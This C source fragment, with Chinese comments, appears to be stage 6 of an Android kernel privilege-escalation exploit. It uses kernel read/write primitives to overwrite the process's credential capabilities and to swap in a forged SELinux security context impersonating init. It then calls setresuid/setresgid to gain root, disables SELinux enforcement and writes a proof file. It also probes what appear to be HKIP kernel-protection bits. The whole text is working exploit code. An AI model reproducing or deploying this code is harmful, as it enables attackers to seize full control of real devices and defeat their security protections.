        /* ---------- 阶段 6 v6：SID=init(1570) 假 tsec + 分步退出码诊断 ---------- */
        int uid0 = 0;
        {
          pin_to_core(0);
          uint64_t off0 = 0;
          noh_kread(hfd, (uintptr_t)(g_text + OFF_PER_CPU_OFFSET), &off0, 8);
          uint64_t eta = g_text + OFF_ENTRY_TASK + off0;
          uint64_t taskp = 0, taskp2 = 0;
          ssize_t o2 = noh_kread(hfd, (uintptr_t)eta, &taskp, 8);
          ssize_t o3 = noh_kread(hfd, (uintptr_t)eta, &taskp2, 8);
          int mypid = (int)getpid();
          if (!(o2 == 8 && taskp == taskp2 && taskp >= 0xffffffc000000000ULL && mypid > 0 && mypid < 0x8000)) return 27;
          uint64_t credp = 0, secp = 0;
          if (noh_kread(hfd, (uintptr_t)(taskp + OFF_TASK_CRED), &credp, 8) != 8 || credp < 0xffffffc000000000ULL) return 28;
          noh_kread(hfd, (uintptr_t)(credp + 0x78), &secp, 8);
          uint64_t full_caps = 0x7fffffffffULL;
          if (noh_kwrite(hfd, (uintptr_t)(credp + 0x38), &full_caps, 8) != 8) return 29;
          if (noh_kwrite(hfd, (uintptr_t)(credp + 0x40), &full_caps, 8) != 8) return 30;
          uint64_t bb[4]; memset(bb, 0, sizeof(bb));
          noh_kread(hfd, (uintptr_t)(credp + 0x28), bb, 32);
          LOG("[*] stage6: E/B patched back inh=%016llx perm=%016llx eff=%016llx bset=%016llx",
              (unsigned long long)bb[0], (unsigned long long)bb[1],
              (unsigned long long)bb[2], (unsigned long long)bb[3]);
          uintptr_t fake_tsec = payload_base + 0x5000;
          uint32_t tsec[6];
          memset(tsec, 0, sizeof(tsec));
          tsec[0] = 1570; tsec[1] = 1570;
          if (noh_kwrite(hfd, fake_tsec, tsec, sizeof(tsec)) != (ssize_t)sizeof(tsec)) return 31;
          uint32_t tb[6]; memset(tb, 0, sizeof(tb));
          noh_kread(hfd, fake_tsec, tb, sizeof(tb));
          LOG("[*] stage6: fake_tsec @%016zx wrote osid=%u sid=%u (readback %u/%u)",
              (size_t)fake_tsec, (unsigned)tsec[0], (unsigned)tsec[1], (unsigned)tb[0], (unsigned)tb[1]);
          if (tb[0] != 1570 || tb[1] != 1570) return 33;
          if (noh_kwrite(hfd, (uintptr_t)(credp + 0x78), &fake_tsec, 8) != 8) return 32;
          uint64_t backsec = 0;
          errno = 0;
          ssize_t rs = noh_kread(hfd, (uintptr_t)(credp + 0x78), &backsec, 8);
          int rse = errno;
          if (rs != 8 || backsec != (uint64_t)fake_tsec) return 40 + (rse > 20 ? 20 : rse);
          /* 确认 SELinux 上下文 */
          int cf = open("/proc/self/attr/current", O_RDONLY|O_CLOEXEC);
          if (cf < 0) { int ce = errno; return 65 + (ce > 20 ? 20 : ce); }
          char ctx[64]; memset(ctx, 0, sizeof(ctx));
          ssize_t cn = read(cf, ctx, 63);
          close(cf);
          if (cn <= 0) return 90 + (int)(-cn > 10 ? 10 : -cn);
          if (strncmp(ctx, "u:r:init", 8) != 0) return 97;
          errno = 0;
          long rg = syscall(SYS_setresgid, 0, 0, 0);
          int eg = errno;
          LOG("[*] stage6: setresgid ret=%ld errno=%d -> gid=%u egid=%u", rg, eg, (unsigned)getgid(), (unsigned)getegid());
          if (rg != 0) return 100 + (eg > 30 ? 30 : eg);
          errno = 0;
          long ru = syscall(SYS_setresuid, 0, 0, 0);
          int eu = errno;
          LOG("[*] stage6: setresuid ret=%ld errno=%d -> uid=%u euid=%u", ru, eu, (unsigned)getuid(), (unsigned)geteuid());
          if (ru != 0) return 140 + (eu > 30 ? 30 : eu);
          {
            uint8_t ub = 0, gb = 0;
            noh_kread(hfd, (uintptr_t)(g_text + OFF_HKIP_UID_BITS + (unsigned)(mypid >> 3)), &ub, 1);
            noh_kread(hfd, (uintptr_t)(g_text + OFF_HKIP_GID_BITS + (unsigned)(mypid >> 3)), &gb, 1);
            LOG("[*] stage6: hkip bits uid=%02x gid=%02x (mask=%02x)",
                (unsigned)ub, (unsigned)gb, (unsigned)(1u << (mypid & 7)));
          }
          if (getuid() == 0 && geteuid() == 0) {
            uid0 = 1;
            int efd = open("/sys/fs/selinux/enforce", O_WRONLY|O_CLOEXEC);
            ssize_t ew = -1; int e_we = 0;
            if (efd >= 0) { errno = 0; ew = write(efd, "0\n", 2); e_we = errno; close(efd); }
            LOG("[*] stage6: setenforce open=%d write=%zd(errno=%d)", efd, ew, e_we);
            int pf = open("/data/local/tmp/stage6_proof.txt", O_CREAT|O_WRONLY|O_TRUNC|O_CLOEXEC, 0644);
            if (pf >= 0) {
              const char *m = "uid0 stage6 v6\n";
              ssize_t w = write(pf, m, strlen(m)); (void)w;
              close(pf);
            }
            struct stat st;
            if (stat("/data/local/tmp/stage6_proof.txt", &st) == 0)
              LOG("[*] stage6: proof file uid=%u", (unsigned)st.st_uid);
            LOG("[+] stage6: UID=0 OK");
            return 0;
          }
          return 175;
        }
